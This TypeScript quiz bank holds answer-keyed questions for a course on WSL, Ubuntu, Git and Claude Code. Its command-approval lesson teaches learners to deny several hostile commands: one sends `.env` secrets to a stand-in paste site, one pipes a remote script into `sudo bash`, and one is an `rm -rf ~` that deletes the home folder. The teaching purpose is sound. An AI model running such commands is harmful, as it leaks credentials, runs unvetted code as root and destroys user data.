import type { QuizQuestion, Source } from "./types.ts";

/*
 * The multiple-choice bank. Rules the tests enforce:
 * - every option in a question has the same number of words;
 * - the correct position varies inside each lesson and across the bank;
 * - every question explains its answer.
 */

const MS = "https://learn.microsoft.com/en-us/windows/wsl/";
const CC = "https://code.claude.com/docs/en/";

const src = (label: string, href: string): Source => ({ label, href });

export const QUESTIONS: QuizQuestion[] = [
  // ---- Lesson 1: Get WSL 2 and a modern Ubuntu
  {
    id: "q-0001-a",
    lesson: "0001",
    prompt: "WSL is already on your PC. Which PowerShell command lists every installed distro with its state and WSL version?",
    options: ["wsl --list --online", "wsl --update --web-download", "wsl --list --verbose", "wsl --set-default Ubuntu"],
    answer: 2,
    explain:
      "`wsl --list --verbose` (short form `wsl -l -v`) shows each installed distribution, whether it is running or stopped, and whether it runs on WSL 1 or WSL 2. `--online` lists distributions you could install.",
    source: src("Microsoft: Basic commands for WSL", `${MS}basic-commands#list-installed-linux-distributions`),
  },
  {
    id: "q-0001-b",
    lesson: "0001",
    prompt: "While you type your new Linux password, nothing appears on the screen. What does that mean?",
    options: ["Typing is hidden on purpose", "The keyboard layout is wrong", "The installation has frozen again", "You need administrator rights first"],
    answer: 0,
    explain:
      "Linux shows nothing while you type a password: no dots, no stars. Microsoft calls this blind typing. Keep typing and press Enter.",
    source: src("Microsoft: Set up your Linux username and password", `${MS}setup/environment#set-up-your-linux-username-and-password`),
  },
  {
    id: "q-0001-c",
    lesson: "0001",
    prompt: "Your default distro is Ubuntu-18.04, and Claude Code lists Ubuntu 20.04 or later as supported. What is the best next step?",
    options: [
      "Keep 18.04 because every Ubuntu release behaves identically",
      "Unregister every distribution now and start from scratch",
      "Install Claude Code on Windows and skip WSL",
      "Install a supported Ubuntu, then make it default",
    ],
    answer: 3,
    explain:
      "Ubuntu 18.04 left standard support in May 2023 and is below Claude Code's stated minimum. Install a current LTS release, check it, and make it the default with `wsl --set-default`. Keep the old distro until you have copied anything you need from it: unregistering deletes it for good.",
    source: src("Claude Code: System requirements", `${CC}setup#system-requirements`),
  },
  {
    id: "q-0001-d",
    lesson: "0001",
    prompt: "What does `sudo apt update && sudo apt upgrade` do?",
    options: [
      "Updates Windows, then restarts the WSL machine",
      "Refreshes package lists, then installs any upgrades",
      "Upgrades WSL itself, then reboots your computer",
      "Removes old packages, then installs newer Ubuntu",
    ],
    answer: 1,
    explain:
      "`apt update` downloads fresh package lists; `apt upgrade` installs newer versions of the packages you already have. `&&` runs the second command only if the first succeeded. Windows does not do this for you.",
    source: src("Microsoft: Update and upgrade packages", `${MS}setup/environment#update-and-upgrade-packages`),
  },

  // ---- Lesson 2: Find your way around the shell
  {
    id: "q-0002-a",
    lesson: "0002",
    prompt: "Your prompt shows `ada@laptop:~/code$`. Which folder are you in?",
    options: ["/mnt/c/code", "/home/ada/code", "/root/code", "/code"],
    answer: 1,
    explain:
      "The prompt reads user@computer:folder$. `~` stands for your home folder, /home/ada, so `~/code` is /home/ada/code.",
    source: src("Ubuntu: The Linux command line for beginners", "https://ubuntu.com/tutorials/command-line-for-beginners"),
  },
  {
    id: "q-0002-b",
    lesson: "0002",
    prompt: "What does `cd ..` do?",
    options: ["Goes to the root folder", "Returns to your home folder", "Jumps to the previous folder", "Moves up one folder level"],
    answer: 3,
    explain:
      "`..` means the parent folder, so `cd ..` moves up one level. `cd` on its own goes home, and `cd -` jumps back to the folder you were in before.",
    source: src("Ubuntu: The Linux command line for beginners", "https://ubuntu.com/tutorials/command-line-for-beginners"),
  },
  {
    id: "q-0002-c",
    lesson: "0002",
    prompt: "You ran `rm notes.txt` by mistake. How do you get the file back?",
    options: ["Drag it out of Trash", "Press Ctrl+Z to undo it", "Restore it from a backup", "Run rm again to toggle"],
    answer: 2,
    explain:
      "`rm` deletes at once. The shell has no Trash and no undo, so a backup or a Git commit is the only way back. That is why you read every `rm` before you approve it.",
    source: src("Ubuntu: The Linux command line for beginners", "https://ubuntu.com/tutorials/command-line-for-beginners"),
  },
  {
    id: "q-0002-d",
    lesson: "0002",
    prompt: "Which command also lists hidden files such as `.bashrc`?",
    options: ["ls -l", "ls -a", "ls -h", "ls -r"],
    answer: 1,
    explain:
      "Names that start with a dot are hidden by default. `-a` lists all files, including those; `-l` adds the long format with permissions and sizes. Together: `ls -la`.",
    source: src("GNU coreutils: ls, which files are listed", "https://www.gnu.org/software/coreutils/manual/html_node/Which-files-are-listed.html"),
  },

  // ---- Lesson 3: Share files between Windows and Linux
  {
    id: "q-0003-a",
    lesson: "0003",
    prompt: "Inside Ubuntu, where is your Windows C: drive?",
    options: ["/c", "/media/c", "/mnt/c", "/windows"],
    answer: 2,
    explain: "WSL mounts each Windows drive under /mnt, so C:\\Users\\ada is /mnt/c/Users/ada in Linux.",
    source: src("Microsoft: Working across file systems", `${MS}filesystems#file-storage-and-performance-across-file-systems`),
  },
  {
    id: "q-0003-b",
    lesson: "0003",
    prompt: "Where should a project you work on with Claude Code in WSL live?",
    options: ["In your Windows Documents folder", "In a OneDrive synced folder", "On your Windows desktop folder", "In your Linux home folder"],
    answer: 3,
    explain:
      "Microsoft recommends keeping files on the same operating system as the tools that use them. Claude Code's docs add that search can be slow or incomplete for projects under /mnt/c. Keep projects in ~/code.",
    source: src("Microsoft: File storage and performance", `${MS}filesystems#file-storage-and-performance-across-file-systems`),
  },
  {
    id: "q-0003-c",
    lesson: "0003",
    prompt: "Which command opens the current Linux folder in Windows File Explorer?",
    options: ["open .", "explorer.exe .", "start .", "xdg-open ."],
    answer: 1,
    explain:
      "`explorer.exe .` starts File Explorer on the folder you are in; mind the final dot. `open .` is the Mac command, and Ubuntu has no such command unless you add an alias (Lesson 8).",
    source: src("Microsoft: View your current directory in File Explorer", `${MS}filesystems#view-your-current-directory-in-windows-file-explorer`),
  },
  {
    id: "q-0003-d",
    lesson: "0003",
    prompt: "Files named `Notes.md` and `notes.md` sit side by side in ~/code. What is true?",
    options: ["Linux treats them as separate", "Linux merged them into one", "Linux deleted the older one", "Linux renamed one of them"],
    answer: 0,
    explain:
      "Linux file names are case-sensitive, so these are two different files. Windows is case-insensitive, which is why such a pair causes trouble when Windows tools touch the folder.",
    source: src("Microsoft: Filename and directory case sensitivity", `${MS}filesystems#filename-and-directory-case-sensitivity`),
  },
  {
    id: "q-0003-e",
    lesson: "0003",
    prompt: "In the File Explorer address bar, which path opens Ada's Linux home folder in the distro named Ubuntu?",
    options: [
      "\\\\wsl.localhost\\home\\ada\\Ubuntu",
      "C:\\Users\\ada\\AppData\\Local\\Ubuntu\\home",
      "\\\\wsl.localhost\\Ubuntu\\home\\ada",
      "\\\\localhost\\Ubuntu\\home\\ada",
    ],
    answer: 2,
    explain:
      "Windows reaches each distro's files through the \\\\wsl.localhost network path, then the distro's name, then the Linux path. Microsoft's docs also use \\\\wsl$ for the same place.",
    source: src("Microsoft: Working across file systems", `${MS}filesystems#view-your-current-directory-in-windows-file-explorer`),
  },

  // ---- Lesson 4: Connect Git and GitHub inside WSL
  {
    id: "q-0004-a",
    lesson: "0004",
    prompt: "You set `user.name` in Git for Windows. Does Git inside WSL see it?",
    options: [
      "Yes, every Windows setting carries over",
      "Only after you restart the computer",
      "No, Linux Git keeps separate settings",
      "Only inside repositories stored on C:",
    ],
    answer: 2,
    explain:
      "Each Git installation reads its own config file: %UserProfile%\\.gitconfig on Windows and ~/.gitconfig in each distro. Set your name and email again inside WSL.",
    source: src("Microsoft: Get started using Git on WSL", `${MS}tutorials/wsl-git#git-config-file-setup`),
  },
  {
    id: "q-0004-b",
    lesson: "0004",
    prompt: "Claude Code, running in WSL, wants to open a pull request with `gh pr create`. What must be true?",
    options: [
      "The repository is stored somewhere under /mnt/c",
      "Docker Desktop is running in the background",
      "gh is installed only on Windows itself",
      "gh is installed and authenticated inside WSL",
    ],
    answer: 3,
    explain:
      "Inside WSL, Claude Code runs Linux commands, and Windows programs are only reachable by their full name, such as `gh.exe`. Install `gh` in Ubuntu from GitHub's apt repository and run `gh auth login` there, as you would on your Mac.",
    source: src("GitHub CLI: Installing gh on Linux", "https://github.com/cli/cli/blob/trunk/docs/install_linux.md"),
  },
  {
    id: "q-0004-c",
    lesson: "0004",
    prompt: "Ubuntu in WSL usually has no system keyring. Where does `gh auth login` keep your token then?",
    options: ["In the Windows Credential Manager", "In a plain text file", "Inside your repository's .git folder", "Nowhere; you log in daily"],
    answer: 1,
    explain:
      "gh tries the system credential store first. If none is found, it falls back to writing the token to a plain text file in your Linux home. Keep your Linux account to yourself, or use Git Credential Manager, which keeps tokens in Windows.",
    source: src("GitHub CLI manual: gh auth login", "https://cli.github.com/manual/gh_auth_login"),
  },
  {
    id: "q-0004-d",
    lesson: "0004",
    prompt: "What does the line `* text=auto eol=lf` in `.gitattributes` do?",
    options: [
      "Keeps text files with Linux line endings",
      "Converts every file to Windows line endings",
      "Tells Git to ignore all text files",
      "Marks every file as a binary file",
    ],
    answer: 0,
    explain:
      "`text=auto` lets Git detect text files and normalize their line endings; `eol=lf` checks them out with LF, the Linux convention. A shell script saved with Windows CRLF endings fails in bash with errors such as `$'\\r': command not found`.",
    source: src("Git: gitattributes", "https://git-scm.com/docs/gitattributes"),
  },

  // ---- Lesson 5: Install and run Claude Code in WSL
  {
    id: "q-0005-a",
    lesson: "0005",
    prompt: "Where do you run Claude Code's install command when you want it inside WSL?",
    options: ["In PowerShell as an administrator", "In the Windows command prompt", "In the Ubuntu terminal window", "In the Microsoft Store app"],
    answer: 2,
    explain:
      "Claude Code's docs: you install and launch `claude` inside the WSL terminal, not from PowerShell or CMD. The Linux installer is `curl -fsSL https://claude.ai/install.sh | bash`, run without sudo.",
    source: src("Claude Code: Install in WSL", `${CC}setup#install-in-wsl`),
  },
  {
    id: "q-0005-b",
    lesson: "0005",
    prompt: "Right after installing, bash says `claude: command not found`. What is the likely fix?",
    options: [
      "Add ~/.local/bin to your PATH variable",
      "Run the installer again with sudo",
      "Restart Windows and try once more",
      "Install Node.js from the Microsoft Store",
    ],
    answer: 0,
    explain:
      "The native installer puts the `claude` launcher in ~/.local/bin. If that folder is not on your PATH, add it in ~/.bashrc and reload. Never use sudo: the installer refuses, because Claude Code lives in your own home folder.",
    source: src("Claude Code: Verify your PATH", `${CC}troubleshoot-install#verify-your-path`),
  },
  {
    id: "q-0005-c",
    lesson: "0005",
    prompt: "`command -v claude` prints a path that starts with `/mnt/c/`. What does that tell you?",
    options: ["The Linux install worked perfectly", "Your PATH is in order", "Claude Code needs sudo now", "WSL found a Windows copy"],
    answer: 3,
    explain:
      "Paths under /mnt/c are Windows files. WSL appends your Windows PATH to Linux by default, so a Windows install can be found first. Install the Linux build and check again: you want a path under /home.",
    source: src("Claude Code: npm install errors in WSL", `${CC}troubleshoot-install#npm-install-errors-in-wsl`),
  },
  {
    id: "q-0005-d",
    lesson: "0005",
    prompt: "What does `claude doctor` do?",
    options: ["Reinstalls everything, overwriting customizations", "Prints read-only installation diagnostics", "Resets your configuration files", "Upgrades every installed package"],
    answer: 1,
    explain:
      "`claude doctor` prints read-only installation and settings diagnostics without starting a session. Inside a session, `/doctor` runs a checkup that can propose fixes for you to confirm.",
    source: src("Claude Code: Verify your installation", `${CC}setup#verify-your-installation`),
  },

  // ---- Lesson 6: Wire up Windows Terminal and VS Code
  {
    id: "q-0006-a",
    lesson: "0006",
    prompt: "In Windows Terminal you press Ctrl+C with no text selected. What happens?",
    options: ["The whole screen gets copied", "The running program gets interrupted", "The current tab gets closed", "The clipboard text gets pasted"],
    answer: 1,
    explain:
      "Windows Terminal copies with Ctrl+C only when text is selected. With nothing selected, the key goes to the program, which normally stops it. Ctrl+Shift+C always copies.",
    source: src("Windows Terminal: Copy action", "https://learn.microsoft.com/en-us/windows/terminal/customize-settings/actions#copy"),
  },
  {
    id: "q-0006-b",
    lesson: "0006",
    prompt: "You are in ~/code/app in Ubuntu. How do you open this folder in VS Code?",
    options: ["vscode .", "open .", "code.exe ~", "code ."],
    answer: 3,
    explain:
      "With the WSL extension installed in VS Code on Windows, `code .` opens the current folder in a VS Code window connected to WSL. The first run downloads a small server into Linux.",
    source: src("VS Code: Developing in WSL", "https://code.visualstudio.com/docs/remote/wsl"),
  },
  {
    id: "q-0006-c",
    lesson: "0006",
    prompt: "In Claude Code on WSL, Ctrl+V pastes text, but you wanted to paste a screenshot. What should you press?",
    options: ["Ctrl+Shift+V", "Cmd+V", "Alt+V", "Shift+Insert"],
    answer: 2,
    explain:
      "Claude Code binds both Ctrl+V and Alt+V to image paste on WSL. Windows Terminal uses Ctrl+V for its own text paste, so use Alt+V.",
    source: src("Claude Code: Keyboard shortcuts", `${CC}interactive-mode#keyboard-shortcuts`),
  },
  {
    id: "q-0006-d",
    lesson: "0006",
    prompt: "When a VS Code window is connected to WSL, where do most extensions run?",
    options: ["Inside WSL", "On Windows", "In Docker", "On GitHub"],
    answer: 0,
    explain:
      "VS Code runs UI extensions such as themes on Windows, and most other extensions inside WSL, next to your files and tools.",
    source: src("VS Code: Developing in WSL", "https://code.visualstudio.com/docs/remote/wsl"),
  },

  // ---- Lesson 7: Read a command before you approve it
  {
    id: "q-0007-a",
    lesson: "0007",
    prompt: "You asked Claude why the tests fail. It asks to run `npm test 2>&1 | tail -n 40`. Your call?",
    options: ["Deny: it deletes files", "Deny: it leaks secrets", "Approve: it runs tests", "Deny: it overwrites history"],
    answer: 2,
    explain:
      "`npm test` runs your project's tests, `2>&1` sends error output along with normal output, and `| tail -n 40` keeps the last 40 lines. Nothing is deleted or sent anywhere, and it is what you asked for.",
    source: src("GNU Bash manual: Redirections", "https://www.gnu.org/software/bash/manual/html_node/Redirections.html"),
  },
  {
    id: "q-0007-b",
    lesson: "0007",
    prompt: "You asked Claude to add `node_modules/` to .gitignore. It asks to run `echo \"node_modules/\" > .gitignore`. Your call?",
    options: ["Deny: it replaces everything", "Approve: it appends safely", "Deny: it leaks secrets", "Approve: it only reads"],
    answer: 0,
    explain:
      "A single `>` replaces the whole file, so every existing line of .gitignore would be lost. Appending needs `>>`: `echo \"node_modules/\" >> .gitignore`.",
    source: src("GNU Bash manual: Redirections", "https://www.gnu.org/software/bash/manual/html_node/Redirections.html"),
  },
  {
    id: "q-0007-c",
    lesson: "0007",
    prompt: "You asked Claude to set up a tool. It asks to run `curl -fsSL https://get.example.dev/setup.sh | sudo bash`. Your call?",
    options: ["Approve: it only reads", "Approve: curl is harmless", "Deny: it replaces everything", "Deny: unknown root script"],
    answer: 3,
    explain:
      "This downloads a script you have not read and runs it as root. Ask Claude where the command came from, read the script first with `curl -fsSL URL | less`, or use the tool's documented install steps.",
  },
  {
    id: "q-0007-d",
    lesson: "0007",
    prompt: "You asked Claude to share an error log. It asks to run `cat .env | curl -X POST --data-binary @- https://paste.example.com`. Your call?",
    options: ["Approve: it only reads", "Deny: it leaks secrets", "Approve: it appends safely", "Deny: it deletes files"],
    answer: 1,
    explain:
      "`.env` files usually hold passwords and API keys, and the pipe sends the file to a website. Deny it. A deny rule such as `Read(./.env)` in your settings blocks Claude from reading the file at all.",
    source: src("Claude Code: Settings files", `${CC}settings#settings-files-and-who-they-affect`),
  },
  {
    id: "q-0007-e",
    lesson: "0007",
    prompt: "You asked Claude to clear a temp folder. It asks to run `rm -rf ~ /code/app/tmp`. Your call?",
    options: ["Approve: it cleans tmp", "Approve: it only reads", "Deny: it deletes home", "Deny: it leaks secrets"],
    answer: 2,
    explain:
      "Look at the space after `~`. The command gets two arguments, `~` (your whole home folder) and `/code/app/tmp`. `-r` recurses and `-f` never asks, so one stray space wipes your home.",
  },
  {
    id: "q-0007-f",
    lesson: "0007",
    prompt: "Claude's push was rejected because the remote has new commits. It asks to run `git push --force origin main`. Your call?",
    options: ["Deny: it overwrites history", "Approve: pushing is routine", "Approve: it only reads", "Deny: it leaks secrets"],
    answer: 0,
    explain:
      "`--force` replaces the remote branch with yours and throws away the commits you have not pulled. Ask Claude to pull and merge, or rebase, instead.",
  },
  {
    id: "q-0007-g",
    lesson: "0007",
    prompt: "In `npm install && npm test`, when does `npm test` run?",
    options: ["Only if npm install fails", "Always, whatever the install returns", "In parallel with the install", "Only if npm install succeeds"],
    answer: 3,
    explain:
      "`&&` runs the next command only if the previous one succeeded. `||` runs it only on failure, and `;` runs it either way.",
    source: src("GNU Bash manual: Lists of commands", "https://www.gnu.org/software/bash/manual/html_node/Lists.html"),
  },

  // ---- Lesson 8: Close the gaps with your Mac
  {
    id: "q-0008-a",
    lesson: "0008",
    prompt: "What is the default shell for new user accounts on current macOS?",
    options: ["bash", "fish", "zsh", "tcsh"],
    answer: 2,
    explain:
      "Apple made zsh the default shell for newly created user accounts starting with macOS Catalina. Ubuntu's default is bash. Everyday commands behave the same in both.",
    source: src("Apple: Use zsh as the default shell on your Mac", "https://support.apple.com/en-us/102360"),
  },
  {
    id: "q-0008-b",
    lesson: "0008",
    prompt: "`sed -i 's/old/new/' notes.txt` works in WSL but fails on your Mac. Why?",
    options: [
      "macOS sed expects an argument after -i",
      "macOS sed cannot edit any text files",
      "macOS sed only runs inside zsh scripts",
      "macOS sed requires sudo for every file",
    ],
    answer: 0,
    explain:
      "GNU sed, on Linux, makes the backup suffix optional. macOS's BSD sed requires one, written `-i ''` when you want none. `sed -i.bak 's/old/new/' notes.txt` works on both and leaves notes.txt.bak behind.",
    source: src("GNU sed manual: Command-line options", "https://www.gnu.org/software/sed/manual/sed.html#Command_002dLine-Options"),
  },
  {
    id: "q-0008-c",
    lesson: "0008",
    prompt: "Which line in ~/.bashrc makes `open .` work in WSL the way it does on your Mac?",
    options: ["export open=explorer.exe", "alias open='explorer.exe'", "alias explorer.exe='open'", "alias open='xdg-open'"],
    answer: 1,
    explain:
      "An alias replaces the first word of a command you type. With `alias open='explorer.exe'` in ~/.bashrc, `open .` runs `explorer.exe .`. Reload with `source ~/.bashrc`.",
    source: src("GNU Bash manual: Aliases", "https://www.gnu.org/software/bash/manual/html_node/Aliases.html"),
  },
  {
    id: "q-0008-d",
    lesson: "0008",
    prompt: "Which shell does Claude Code use for its Bash tool inside WSL, by default?",
    options: ["Always zsh, like macOS", "PowerShell through Windows interop", "Your $SHELL, usually bash", "The Windows command prompt"],
    answer: 2,
    explain:
      "Claude Code uses your $SHELL when it is bash or zsh, and reads ~/.bashrc or ~/.zshrc to pick up your aliases and functions. On Ubuntu that is bash. The CLAUDE_CODE_SHELL variable overrides the choice.",
    source: src("Claude Code: Environment variables", `${CC}env-vars`),
  },
  {
    id: "q-0008-e",
    lesson: "0008",
    prompt: "Where do aliases for interactive bash shells usually belong?",
    options: ["~/.zshrc", "~/.gitconfig", "/etc/hosts", "~/.bashrc"],
    answer: 3,
    explain:
      "Bash reads ~/.bashrc when it starts an interactive shell that is not a login shell, which is what a new terminal tab usually is. ~/.zshrc is the zsh equivalent on your Mac.",
    source: src("GNU Bash manual: Bash startup files", "https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html"),
  },

  // ---- Lesson 9: Maintain, back up and fix WSL
  {
    id: "q-0009-a",
    lesson: "0009",
    prompt: "You changed `.wslconfig`. What has to happen before the change takes effect?",
    options: ["Windows must install an update", "You must sign out first", "WSL must stop running completely", "Ubuntu must run apt upgrade"],
    answer: 2,
    explain:
      "WSL reads its settings when it starts. Run `wsl --shutdown`, or close every distro and wait about 8 seconds, then open Ubuntu again.",
    source: src("Microsoft: The 8 second rule", `${MS}wsl-config#the-8-second-rule-for-configuration-changes`),
  },
  {
    id: "q-0009-b",
    lesson: "0009",
    prompt: "What does `wsl --unregister Ubuntu` do?",
    options: [
      "Deletes the distribution and all its files",
      "Hides the distribution from the Start menu",
      "Stops the distribution until you restart Windows",
      "Moves the distribution into a backup folder",
    ],
    answer: 0,
    explain:
      "Unregistering permanently deletes all data, settings and software in that distribution. Export a backup first with `wsl --export`.",
    source: src("Microsoft: Unregister a Linux distribution", `${MS}basic-commands#unregister-or-uninstall-a-linux-distribution`),
  },
  {
    id: "q-0009-c",
    lesson: "0009",
    prompt: "You forgot your Linux password. Which PowerShell command starts the fix?",
    options: ["sudo passwd root", "wsl --list --online", "wsl --update --web-download", "wsl -u root"],
    answer: 3,
    explain:
      "`wsl -u root` opens your default distro as root without a password. There, `passwd yourname` sets a new password, and `exit` leaves.",
    source: src("Microsoft: Set up your Linux username and password", `${MS}setup/environment#set-up-your-linux-username-and-password`),
  },
  {
    id: "q-0009-d",
    lesson: "0009",
    prompt: "Which command saves a full backup of the Ubuntu distro as a file?",
    options: ["cp -r Ubuntu ubuntu.tar", "wsl --export Ubuntu ubuntu.tar", "wsl --backup Ubuntu ubuntu.tar", "tar -cf ubuntu.tar Ubuntu"],
    answer: 1,
    explain:
      "`wsl --export <Distro> <FileName>` writes a snapshot of the whole distribution, a tar file by default. `wsl --import` restores it as a new distribution.",
    source: src("Microsoft: Export a distribution", `${MS}basic-commands#export-a-distribution`),
  },
  {
    id: "q-0009-e",
    lesson: "0009",
    prompt: "A web app runs inside Ubuntu on port 3000. Which address opens it in your Windows browser?",
    options: ["http://ubuntu.local:3000", "http://wsl.localhost:3000", "http://windows:3000", "http://localhost:3000"],
    answer: 3,
    explain:
      "In WSL's default NAT networking mode, Windows apps such as your browser reach Linux servers at localhost, just as they would a server running on Windows.",
    source: src("Microsoft: Accessing Linux apps from Windows", `${MS}networking#accessing-linux-networking-apps-from-windows-localhost`),
  },
];
